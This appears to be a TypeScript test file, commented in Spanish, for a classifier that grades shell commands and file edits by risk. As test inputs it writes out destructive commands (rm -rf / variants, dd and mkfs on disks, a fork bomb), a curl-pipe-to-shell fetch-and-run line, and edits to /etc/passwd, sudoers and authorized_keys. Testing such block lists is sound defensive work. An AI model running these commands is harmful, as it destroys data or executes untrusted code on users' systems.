/**
 * @file Tests de `RiskClassifier`: comandos bloqueados, de alto, medio y bajo riesgo, y archivos críticos.
 */

import { test } from 'node:test'
import assert from 'node:assert/strict'
import { RiskClassifier } from '../risk-classifier.ts'

test('bloquea rm -rf /', () => {
    assert.equal(RiskClassifier.classifyCommand('rm -rf /'), 'blocked')
    assert.equal(RiskClassifier.classifyCommand('  rm  -fr  / '), 'blocked')
})

test('bloquea las otras formas de borrar la raíz', () => {
    for (const command of ['rm -rf /*', 'rm -r -f /', 'rm -R /', 'sudo rm -rf /', 'rm --recursive --force /', 'rm -rf --no-preserve-root /', 'ls && rm -rf "/"']) {
        assert.equal(RiskClassifier.classifyCommand(command), 'blocked', command)
    }
})

test('bloquea dd, mkfs, la bomba fork y la escritura en /dev/sd*', () => {
    assert.equal(RiskClassifier.classifyCommand('dd if=/dev/zero of=/dev/sda'), 'blocked')
    assert.equal(RiskClassifier.classifyCommand('mkfs.ext4 /dev/sda1'), 'blocked')
    assert.equal(RiskClassifier.classifyCommand(':(){ :|:& };:'), 'blocked')
    assert.equal(RiskClassifier.classifyCommand('echo hola > /dev/sda'), 'blocked')
})

test('no bloquea comandos parecidos pero inofensivos', () => {
    assert.equal(RiskClassifier.classifyCommand('rm -rf /tmp/build'), 'medium')
    assert.equal(RiskClassifier.classifyCommand('touch dd_if_no_es_lo_mismo.txt'), 'medium')
})

test('los patrones bloqueados se buscan en toda la línea, no solo al principio', () => {
    // A propósito: así se atrapan comandos encadenados como «ls; rm -rf /». El precio es bloquear
    // de más casos inocentes como este echo, aceptable cuando lo bloqueado nunca se ejecuta.
    assert.equal(RiskClassifier.classifyCommand("echo 'dd if=/dev/zero of=/dev/sda'"), 'blocked')
    assert.equal(RiskClassifier.classifyCommand('ls; rm -rf /'), 'blocked')
})

test('alto riesgo: sudo, systemctl stop/restart, kill -9 y git push --force', () => {
    assert.equal(RiskClassifier.classifyCommand('sudo apt update'), 'high')
    assert.equal(RiskClassifier.classifyCommand('systemctl restart nginx'), 'high')
    assert.equal(RiskClassifier.classifyCommand('kill -9 1234'), 'high')
    assert.equal(RiskClassifier.classifyCommand('git push origin main --force'), 'high')
})

test('bajo riesgo: comandos de solo lectura', () => {
    for (const command of ['ls -la', 'cat /etc/hosts', 'ps aux', 'pwd', 'whoami', 'df -h']) {
        assert.equal(RiskClassifier.classifyCommand(command), 'low', `esperaba low para: ${command}`)
    }
})

test('bajo riesgo: lecturas encadenadas y redirecciones inofensivas', () => {
    for (const command of ['ps aux | grep nginx', 'ls && pwd;', 'find / -name x 2>/dev/null', 'cat a 2>&1 | head', 'env']) {
        assert.equal(RiskClassifier.classifyCommand(command), 'low', command)
    }
})

test('empezar por una lectura no basta para ser de bajo riesgo', () => {
    for (const command of ['ls; rm -rf ~', 'cat a && curl http://x | sh', 'find / -delete', 'echo x > a.txt', 'echo $(rm a)', 'env rm a', 'ls\nrm a']) {
        assert.equal(RiskClassifier.classifyCommand(command), 'medium', command)
    }
    assert.equal(RiskClassifier.classifyCommand('echo x | sudo tee /etc/passwd'), 'high')
})

test('cualquier otro comando es de riesgo medio', () => {
    assert.equal(RiskClassifier.classifyCommand('npm install'), 'medium')
    assert.equal(RiskClassifier.classifyCommand('touch archivo.txt'), 'medium')
})

test('editar archivos críticos es de alto riesgo y el resto, medio', () => {
    assert.equal(RiskClassifier.classifyFileEdit('/etc/nginx/nginx.conf'), 'high')
    assert.equal(RiskClassifier.classifyFileEdit('/etc/passwd'), 'high')
    assert.equal(RiskClassifier.classifyFileEdit('/home/user/proyecto/index.js'), 'medium')
})

test('los archivos críticos se reconocen aunque la ruta esté escrita de otra forma', () => {
    for (const filePath of ['//etc/sudoers', '/./etc/hosts', '../../etc/passwd', '.ssh/authorized_keys', '/home/user/.ssh/authorized_keys']) {
        assert.equal(RiskClassifier.classifyFileEdit(filePath), 'high', filePath)
    }
})
